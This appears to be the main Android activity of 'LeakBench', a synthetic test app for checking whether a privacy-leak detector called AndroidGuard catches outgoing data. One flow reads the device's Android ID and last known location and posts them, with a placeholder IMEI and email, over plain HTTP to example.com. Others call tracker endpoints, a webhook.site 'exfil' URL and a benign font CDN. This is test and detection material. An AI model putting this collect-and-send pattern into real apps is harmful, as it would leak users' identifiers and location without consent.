package com.fyp.leakbench;

import android.app.Activity;
import android.content.Context;
import android.graphics.Color;
import android.location.Location;
import android.location.LocationManager;
import android.os.Bundle;
import android.provider.Settings;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

import javax.net.ssl.HttpsURLConnection;

/**
 * Controlled Synthetic Ground-Truth Benchmark App for AndroidGuard Evaluation & Panel Live Demo.
 * Exercises:
 *   1. Confirmed Cleartext HTTP PII Leak (Static source-to-sink + plaintext HTTP payload)
 *   2. Correlated Risk (HTTPS tracker endpoints paired with static privacy-to-network code)
 *   3. Suspicious Out-of-Band Exfiltration Collector (webhook.site)
 *   4. Benign Static Asset CDN Negative Control (fonts.gstatic.com)
 */
public class MainActivity extends Activity {

    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private TextView logView;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#F4F6F9"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = 40;
        root.setPadding(pad, 60, pad, pad);

        TextView title = new TextView(this);
        title.setText("LeakBench — Ground-Truth Test App");
        title.setTextSize(20f);
        title.setTextColor(Color.parseColor("#0D1B2A"));
        title.setPadding(0, 0, 0, 12);
        root.addView(title);

        TextView subtitle = new TextView(this);
        subtitle.setText("Start AndroidGuard Live VPN on 'LeakBench', then tap any flow below to test detection.");
        subtitle.setTextSize(13f);
        subtitle.setTextColor(Color.parseColor("#415A77"));
        subtitle.setPadding(0, 0, 0, 28);
        root.addView(subtitle);

        root.addView(makeButton("Run All 4 Benchmark Flows", "#1565C0", this::runAllFlows));
        root.addView(makeButton("1. Confirmed Leak (Cleartext HTTP PII)", "#B71C1C", this::triggerConfirmedCleartextLeak));
        root.addView(makeButton("2. Correlated Risk (HTTPS Trackers)", "#E65100", this::triggerCorrelatedTracker));
        root.addView(makeButton("3. Suspicious Webhook Bin (webhook.site)", "#6A1B9A", this::triggerSuspiciousWebhook));
        root.addView(makeButton("4. Benign CDN Control (fonts.gstatic.com)", "#2E7D32", this::triggerBenignCdn));

        logView = new TextView(this);
        logView.setText("Ready. Tap a test button.\n");
        logView.setTextSize(12f);
        logView.setTextColor(Color.parseColor("#1B263B"));
        logView.setBackgroundColor(Color.WHITE);
        logView.setPadding(24, 24, 24, 24);
        LinearLayout.LayoutParams logParams = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        logParams.topMargin = 24;
        logView.setLayoutParams(logParams);
        root.addView(logView);

        scroll.addView(root);
        setContentView(scroll);
    }

    private Button makeButton(String label, String hexColor, Runnable action) {
        Button btn = new Button(this);
        btn.setText(label);
        btn.setTextColor(Color.WHITE);
        btn.setBackgroundColor(Color.parseColor(hexColor));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
        );
        lp.bottomMargin = 18;
        btn.setLayoutParams(lp);
        btn.setOnClickListener(v -> executor.execute(action));
        return btn;
    }

    private void appendLog(String msg) {
        runOnUiThread(() -> logView.append("• " + msg + "\n"));
    }

    private String collectSyntheticAndApiData() {
        String androidId = "demo_device_id";
        try {
            String realId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            if (realId != null && !realId.isEmpty()) {
                androidId = realId;
            }
        } catch (Throwable ignored) { }

        double lat = 33.6844;
        double lon = 73.0479;
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            if (lm != null) {
                Location loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                if (loc != null) {
                    lat = loc.getLatitude();
                    lon = loc.getLongitude();
                }
            }
        } catch (SecurityException ignored) {
        } catch (Throwable ignored) { }

        return "imei=358240051111110&android_id=" + androidId + "&lat=" + lat + "&lon=" + lon + "&email=bench@test.local";
    }

    private void triggerConfirmedCleartextLeak() {
        appendLog("Sending cleartext HTTP PII to http://example.com...");
        try {
            String payload = collectSyntheticAndApiData();
            URL url = new URL("http://example.com/collect?" + payload);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            try (OutputStream os = conn.getOutputStream()) {
                os.write(payload.getBytes(StandardCharsets.UTF_8));
                os.flush();
            }
            int code = conn.getResponseCode();
            conn.disconnect();
            appendLog("HTTP PII Leak sent (status " + code + ")");
        } catch (Exception e) {
            appendLog("HTTP flow error: " + e.getMessage());
        }
    }

    private void triggerCorrelatedTracker() {
        performHttpsGet("https://graph.facebook.com/", "Meta Tracker");
        performHttpsGet("https://eu.i.posthog.com/", "PostHog Analytics");
    }

    private void triggerSuspiciousWebhook() {
        performHttpsGet("https://webhook.site/androidguard-bench-test", "Webhook Exfil Bin");
    }

    private void triggerBenignCdn() {
        performHttpsGet("https://fonts.gstatic.com/", "Benign Google Fonts CDN");
    }

    private void runAllFlows() {
        triggerConfirmedCleartextLeak();
        triggerCorrelatedTracker();
        triggerSuspiciousWebhook();
        triggerBenignCdn();
        appendLog("All 4 ground-truth flows finished.");
    }

    private void performHttpsGet(String urlStr, String label) {
        appendLog("Connecting " + label + " (" + urlStr + ")...");
        try {
            URL url = new URL(urlStr);
            HttpsURLConnection conn = (HttpsURLConnection) url.openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestMethod("GET");
            int code = conn.getResponseCode();
            conn.disconnect();
            appendLog(label + " done (HTTP " + code + ")");
        } catch (Exception e) {
            appendLog(label + " note: " + e.getMessage());
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        executor.shutdownNow();
    }
}
